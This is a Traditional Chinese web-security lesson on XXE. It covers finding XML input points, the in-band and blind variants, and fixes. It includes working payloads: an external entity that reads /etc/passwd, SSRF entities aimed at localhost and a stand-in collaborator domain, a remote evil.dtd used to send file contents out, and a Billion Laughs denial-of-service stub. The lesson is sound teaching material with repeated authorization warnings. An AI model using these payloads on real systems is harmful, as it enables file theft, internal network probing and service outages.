---
layout: page
title: "W104：XXE"
---

# W104：XXE

## 一、為什麼要學這個（概念）

XML External Entity（XXE，XML 外部實體）是一種針對處理 XML 輸入的應用程式的漏洞。當應用程式的 XML 剖析器（XML Parser）被設定為允許處理 DTD（Document Type Definition）中的外部實體時，攻擊者可以在 XML 中定義外部實體，指向本地檔案或遠端伺服器，誘導剖析器讀取這些內容並回傳，進而導致資訊外洩、伺服器端請求偽造（SSRF）或拒絕服務。

XXE 之所以危險，是因為許多程式語言與函式庫預設會處理 DTD，開發者若未刻意關閉這個功能，應用程式就會自動處理惡意 XML 中的外部實體指令。

常見的 XXE 影響包括：

1. **本地檔案讀取**：透過 `file://` 協定讀取伺服器上的敏感檔案，如 `/etc/passwd`、應用程式設定檔、原始碼。
2. **SSRF**：透過 `http://` 或 `https://` 協定，讓伺服器對內部或外部網址發出請求，這與 W103 的 SSRF 原理相同，但載體是 XML。
3. **拒絕服務（DoS）**：透過「億萬次笑聲」（Billion Laughs）攻擊，定義遞迴擴展的實體，耗盡伺服器記憶體與 CPU。
4. **連埠掃描與內網探查**：配合錯誤訊息或回應時間，探查內網服務。

XXE 通常分為「有回應（In-band XXE）」與「無回應（Blind XXE）」。有回應時，剖析器會將外部實體的內容直接放回回應 XML 中，攻擊者可直接讀取檔案內容；無回應時，需透過外部參數實體或側邊管道來驗證。

本課的目標是讓你認識 XXE 的運作原理、發現 XML 輸入點、建構測試 payload，並在實驗環境中安全驗證。

## 二、實作步驟

以下以一個假想的「用戶資料匯入」功能為例，應用程式接受 XML 格式的使用者檔案，剖析後顯示使用者資料。請僅在有授權的實驗環境操作。

### 步驟 1：尋找 XML 輸入點

瀏覽應用程式，找出接受 XML 內容的功能，常見例子：

- XML 檔案上傳與匯入（聯絡人、產品目錄、使用者資料）
- SOAP API 請件（以 XML 為載體的 Web Service）
- RSS/Atom 訂閱來源驗證
- Office 文件（docx、xlsx）匯入，這些檔案內部包含 XML
- SVG 圖片上傳（SVG 是以 XML 為基礎的格式）

在發送請件時，將 `Content-Type` 設為 `application/xml` 或 `text/xml`，觀察伺服器是否會嘗試剖析 XML。

### 步驟 2：建構基本 XXE 測試 payload

建立一個含有 DTD 與外部實體的 XML。以下範例嘗試讀取 `/etc/passwd`：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<user>
  <name>&xxe;</name>
</user>
```

將此 XML 作為請件體發送給目標，觀察回應：

- 若回應中出現 `/etc/passwd` 的內容（如 `root:x:0:0:`），代表存在有回應的 XXE。
- 若回應正常但未出現檔案內容，可能是無回應 XXE，或剖析器已關閉外部實體處理。

### 步驟 3：測試 SSRF 與遠端實體

將外部實體指向你控制的伺服器或內網目標：

```xml
<!ENTITY xxe SYSTEM "http://your-collaborator-domain/xxe-test">
```

或指向內網：

```xml
<!ENTITY xxe SYSTEM "http://127.0.0.1:8080/">
```

觀察你的伺服器存取日誌或目標伺服器的回應，確認伺服器確實發出了外部請求。

### 步驟 4：Blind XXE 的驗證方式

若應用程式不會將外部實體內容回傳，可使用外部參數實體（Parameter Entity）配合你的伺服器：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY % xxe SYSTEM "http://your-collaborator-domain/evil.dtd">
  %xxe;
]>
<user><name>test</name></user>
```

在 `evil.dtd` 中再定義內部實體並讀取檔案，再將內容發送回你的伺服器。此方法較複雜，適用於無回應情境。

也可透過觀察伺服器回應時間差異，或觸發伺服器對不存在網址的請求並記錄 DNS 查詢，來推斷 Blind XXE 是否存在。

### 步驟 5：億萬次笑聲 DoS 測試（僅限實驗環境）

建構遞迴擴展的實體：

```xml
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  ...
]>
```

注意：此測試會耗盡伺服器資源，僅在完全掌控、不影響他人的實驗環境進行，且應事先取得明確授權。

### 步驟 6：確認影響並停止

確認 XXE 存在後，記錄漏洞參數、可讀取的檔案、是否能對內網發出請求，即可完成驗證。不要嘗試讀取非實驗環境的敏感檔案，或對內網服務進行進一步攻擊。

## 三、作業清單

完成本課後，請確認你能獨立做到以下項目：

- [ ] 能找出應用程式中接受 XML 輸入的功能與端點。
- [ ] 能建構含 DTD 與外部實體的 XML 測試 payload。
- [ ] 能透過 `file://` 協定嘗試讀取本地檔案，並觀察回應。
- [ ] 能透過 `http://` 協定驗證伺服器是否對外部網址發出請求（SSRF）。
- [ ] 能區分有回應 XXE 與 Blind XXE，並選用對應驗證方法。
- [ ] 了解外部參數實體在 Blind XXE 驗證中的角色。
- [ ] 了解 XXE 可能導致的拒絕服務風險，並知曉僅在授權環境測試。
- [ ] 知道 XXE 的修復方案：停用 DTD 與外部實體處理，或使用安全的剖析器設定。

## 四、分級提示

<details>
<summary>提示 1（基礎）：哪些地方會輸入 XML？</summary>

尋找上傳 `.xml` 檔案、呼叫 SOAP API、匯入 Office 文件或 SVG 圖片的功能。請件標頭若為 `application/xml`、`text/xml`，且伺服器會對內容做剖析，即是 XXE 的潛在輸入點。
</details>

<details>
<summary>提示 2（進階）：如何確認讀取的是本地檔案？</summary>

將外部實體指向 `file:///etc/passwd`（Linux）或 `file:///C:/Windows/win.ini`（Windows），若回應 XML 中出現這些檔案的典型內容，即確認 XXE 可讀取本地檔案。若回應無變化，可能是剖析器已關閉外部實體，或為 Blind XXE。
</details>

<details>
<summary>提示 3（破題）：沒有回應內容怎麼驗證 XXE？</summary>

使用外部參數實體（`<!ENTITY % xxe SYSTEM "http://你的伺服器/evil.dtd">`）讓伺服器向你的伺服器請求一個惡意 DTD，再由該 DTD 讀取本地檔案並將內容發回你的伺服器。若你的伺服器收到請求，即確認 Blind XXE 存在。
</details>

<details>
<summary>答案參考（不含 Flag/密碼）</summary>

XXE 的核心在於 XML 剖析器處理 DTD 外部實體時，未區分可信任與不可信任的來源，導致伺服器讀取不應公開的檔案或發出不應發出的網路請求。驗證成功的標準是伺服器實際讀取了本地檔案、或向外部網址發出請求。修復方案包括：在剖析器中停用 DTD 處理與外部實體解析、使用不支援 DTD 的剖析器（如 libxml2 的 `XML_PARSE_NONET`、`XML_PARSE_DTDATTR` 關閉）、對輸入做嚴格的 schema 驗證。本課不提供任何靶機 Flag、敏感檔案內容或內網存取資訊。
</details>

---
[回中階 Web 課程目錄](../index.html) | [回課程結構](../STRUCTURE.html)
